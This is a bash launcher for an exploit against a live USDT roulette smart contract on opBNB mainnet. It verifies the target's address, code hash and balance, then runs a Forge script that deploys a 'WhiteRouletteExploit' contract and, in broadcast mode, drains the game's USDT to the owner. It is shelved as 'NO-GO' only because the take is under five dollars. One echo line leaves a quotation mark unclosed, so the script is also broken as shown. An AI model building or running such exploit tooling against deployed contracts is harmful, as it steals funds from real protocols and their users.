#!/usr/bin/env bash
# EX-190 guarded launcher — White Protocol USDT roulette (opBNB chain id 204).
# VERDICT: NO-GO (live net ~$1.13 on-chain; all White contract holdings ~$2.51 < $5).
# Default mode is --dry-run (no key needed, no transaction signed/sent).
set -euo pipefail
cd "$(dirname "$0")"

MODE="${1:---dry-run}"
if [[ "$MODE" != "--dry-run" && "$MODE" != "--broadcast" ]]; then
  echo "Usage: $0 [--dry-run|--broadcast]" >&2
  exit 2
fi

GAME="0x1e9a3601c468c4605a319e90e3a6f6d264d14792"
USDT="0x9e5AAC1Ba1a2e6aEd6b32689DFcF62A509Ca96f3"
EXPECTED_GAME_CODEHASH="0x946fb7fe079b6a6e0cf55efd90706b013f8e33d282de61a8ca56f89df359ecc4"
RPC_URL="${RPC_URL:-https://opbnb-mainnet-rpc.bnbchain.org}"

CHAIN_ID="$(cast chain-id --rpc-url "$RPC_URL")"
if [[ "$CHAIN_ID" != "204" ]]; then
  echo "ABORT: RPC chain id=$CHAIN_ID expected 204 (opBNB)" >&2
  exit 1
fi
BLOCK="$(cast block-number --rpc-url "$RPC_URL")"
GAME_HASH="$(cast keccak "$(cast code "$GAME" --rpc-url "$RPC_URL")")"
if [[ "$GAME_HASH" != "$EXPECTED_GAME_CODEHASH" ]]; then
  echo "ABORT: game codehash mismatch got $GAME_HASH expected $EXPECTED_GAME_CODEHASH" >&2
  exit 1
fi
GAME_BAL="$(cast call "$USDT" "balanceOf(address)(uint256)" "$GAME" --rpc-url "$RPC_URL" | awk '{print $1}')"
if (( GAME_BAL < 1144800000000000000 )); then
  echo "ABORT: game USDT balance=$GAME_BAL < pinned 1144800000000000000 (already drained)" >&2
  exit 1
fi
BETTING_TOKEN="$(cast call "$GAME" "bettingToken()(address)" --rpc-url "$RPC_URL")"
if [[ "${BETTING_TOKEN,,}" != "${USDT,,}" ]]; then
  echo "ABORT: bettingToken=$BETTING_TOKEN != $USDT" >&2
  exit 1
fi

STEP_CODE="${STEP_CODE:-1}"
HELPER_ADDRESS="${HELPER_ADDRESS:-0x0000000000000000000000000000000000000000}"
RECIPIENT="${RECIPIENT:-}"
BET_AMOUNT="${BET_AMOUNT:-100000000}"
REQUIRED_OUTCOME="${REQUIRED_OUTCOME:-0}"

echo "EX-190 preflight"
echo "  chain_id=204 block=$BLOCK game=$GAME codehash=946fb7fe..."
echo "  game_usdt_balance=$GAME_BAL (1.1448 USDT) bettingToken=USDT minBet=1e8 wei"
echo "  step_code=$STEP_CODE helper=$HELPER_ADDRESS bet_amount=$BET_AMOUNT required_outcome=$REQUIRED_OUTCOME"
echo "  VERDICT NO-GO: max extractable ~1.1448 USDT (~\$1.15 after DEX exit); all White holdings ~\$2.53 < \$5.

if [[ "$MODE" == "--dry-run" ]]; then
  DRY_RUN=1 STEP_CODE="$STEP_CODE" HELPER_ADDRESS="$HELPER_ADDRESS" \
    RECIPIENT="${RECIPIENT:-0x000000000000000000000000000000000000dEaD}" \
    BET_AMOUNT="$BET_AMOUNT" REQUIRED_OUTCOME="$REQUIRED_OUTCOME" \
    forge script script/EX190.s.sol:EX190 --rpc-url "$RPC_URL" -vvv
  echo "DRY-RUN complete (no transaction signed or broadcast)."
  exit 0
fi

# Broadcast mode gates
if [[ "${CONFIRM_BROADCAST:-}" != "I_UNDERSTAND_SEND_OPBNB_TX" ]]; then
  echo "ABORT: --broadcast requires CONFIRM_BROADCAST=I_UNDERSTAND_SEND_OPBNB_TX" >&2
  exit 3
fi
if [[ "${ACKNOWLEDGE_NO_GO:-}" != "YES_I_UNDERSTAND_BELOW_5_USD" ]]; then
  echo "ABORT: NO-GO verdict; also set ACKNOWLEDGE_NO_GO=YES_I_UNDERSTAND_BELOW_5_USD" >&2
  exit 3
fi
if [[ -z "${PRIVATE_KEY:-}" ]]; then
  echo "ABORT: PRIVATE_KEY must be set in environment (never on command line)" >&2
  exit 3
fi
if [[ "$STEP_CODE" == "2" && "$HELPER_ADDRESS" == "0x0000000000000000000000000000000000000000" ]]; then
  echo "ABORT: STEP_CODE=2 requires HELPER_ADDRESS deployed by STEP_CODE=1" >&2
  exit 3
fi
if [[ "$STEP_CODE" == "1" ]]; then
  echo "  NOTE: step 1 deploys WhiteRouletteExploit in one tx; then run STEP_CODE=2 with HELPER_ADDRESS."
  echo "  NOTE: opBNB has a centralized sequencer; no Flashbots/MEV-Blocker private relay was found for opBNB."
fi
DRY_RUN=0 STEP_CODE="$STEP_CODE" HELPER_ADDRESS="$HELPER_ADDRESS" \
  RECIPIENT="${RECIPIENT:-}" BET_AMOUNT="$BET_AMOUNT" REQUIRED_OUTCOME="$REQUIRED_OUTCOME" \
  forge script script/EX190.s.sol:EX190 --rpc-url "$RPC_URL" --broadcast -vvv
echo "BROADCAST submitted. Re-check USDT balance and claimed reward; sweep already transfers to owner."
